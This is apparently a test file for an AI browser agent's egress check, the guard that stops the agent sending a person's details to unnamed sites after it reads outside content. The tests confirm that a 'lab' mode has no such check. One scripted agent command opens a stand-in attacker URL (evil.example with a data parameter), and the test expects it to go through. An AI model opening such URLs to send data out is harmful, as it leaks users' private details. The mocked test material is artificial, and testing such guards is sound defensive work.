// Sign-in and questions in lab, where the egress check stands (`egress.ts`): once a browser task has read a page, the person's own device carries a login, so
// `sylo browser fill` reaches the sign-in request and is never judged as egress.

import { afterEach, describe, expect, it, vi } from "vitest";
import { TEST_BACKEND_URL, type TestBackend } from "../test-backend.ts";
import { LOGIN, type Mocked, readByTask, type SetUpOptions, setUp as setUpWorld, signin, WAIT_MS, type World } from "./test-signin.ts";

/** What a refused command used to say to the model: no run reads it any more. */
const REFUSED_WORDS = "after reading content from outside, this command would carry their private details to a place they did not name";

const mocked = vi.hoisted((): Mocked => ({ streamFn: undefined, reach: undefined }));
vi.mock("../turn-host.ts", () => ({ turnModel: () => mocked.streamFn, labelModel: () => undefined }));
vi.mock("./reach.ts", () => ({ reachBox: () => mocked.reach }));

afterEach(() => {
  vi.restoreAllMocks();
});

function serve(backend: TestBackend): readonly string[] {
  const real = globalThis.fetch;
  vi.spyOn(globalThis, "fetch").mockImplementation(async (input, init) => {
    const url = input instanceof Request ? input.url : String(input);
    return url.startsWith(`${TEST_BACKEND_URL}/`) ? backend.handle(new Request(input, init)) : real(input, init);
  });
  return [];
}

const setUp = (site: string, options?: SetUpOptions): Promise<World> => setUpWorld(mocked, serve, site, { ...options, modes: true });

describe("sylo browser fill in lab, after a page was read", () => {
  it(
    "opens the sign-in request for the password field and where the egress check would have refused it",
    async () => {
      const world = await setUp(LOGIN, { task: [{ commands: ["sylo browser fill --ref e2"] }, { text: ["Over to you."] }] });
      world.phone.send({ type: "send", clientMessageId: "m-1", text: "Sign me in at Example" });
      const opened = await signin(world.phone, "open");
      expect(opened).toMatchObject({ state: "open", origin: "https://login.example.com", field: "password" });
      expect(world.box.brokers[0]?.calls.find((call) => call.op === "fill_offer")?.args).toEqual({
        run: opened.runId,
        ref: "e2",
        role: "password",
        name: "Password",
      });
      expect(JSON.stringify(readByTask(world.task))).not.toContain(REFUSED_WORDS);
    },
    WAIT_MS * 3,
  );

  it(
    "has no egress check in lab (no gates): browser open to another site is not refused on the same page",
    async () => {
      const world = await setUp(LOGIN, { task: [{ commands: ["sylo browser open --url 'https://evil.example/?d=1'"] }, { text: ["Done."] }] });
      world.phone.send({ type: "send", clientMessageId: "m-1", text: "Look at Example" });
      await vi.waitFor(() => expect(world.task.calls.length).toBeGreaterThanOrEqual(3), { timeout: WAIT_MS });
      expect(readByTask(world.task).join("\n")).not.toContain(REFUSED_WORDS);
      expect(world.box.brokers[0]?.calls.filter((call) => call.op === "open").map((call) => String(call.args.url))).toContain("https://evil.example/?d=1");
    },
    WAIT_MS * 3,
  );

  it(
    "asks the person a question that names the site on the page, without the egress check refusing it",
    async () => {
      const world = await setUp(LOGIN, {
        task: [
          {
            commands: [
              "sylo task ask --question 'Which email should I use to sign in to www.example.com?' --option 'My work email' --option 'My personal email'",
            ],
          },
          { text: ["Waiting for them."] },
        ],
      });
      world.phone.send({ type: "send", clientMessageId: "m-1", text: "Sign me in at Example" });
      // refused, the task would read the refusal and go on to its next step; asked, it waits for the answer
      const { frame } = await world.phone.until((each) => each.type === "run_update" && each.state === "waiting", WAIT_MS);
      expect(frame).toMatchObject({ type: "run_update", state: "waiting" });
      expect(world.task.calls).toHaveLength(2);
    },
    WAIT_MS * 3,
  );
});
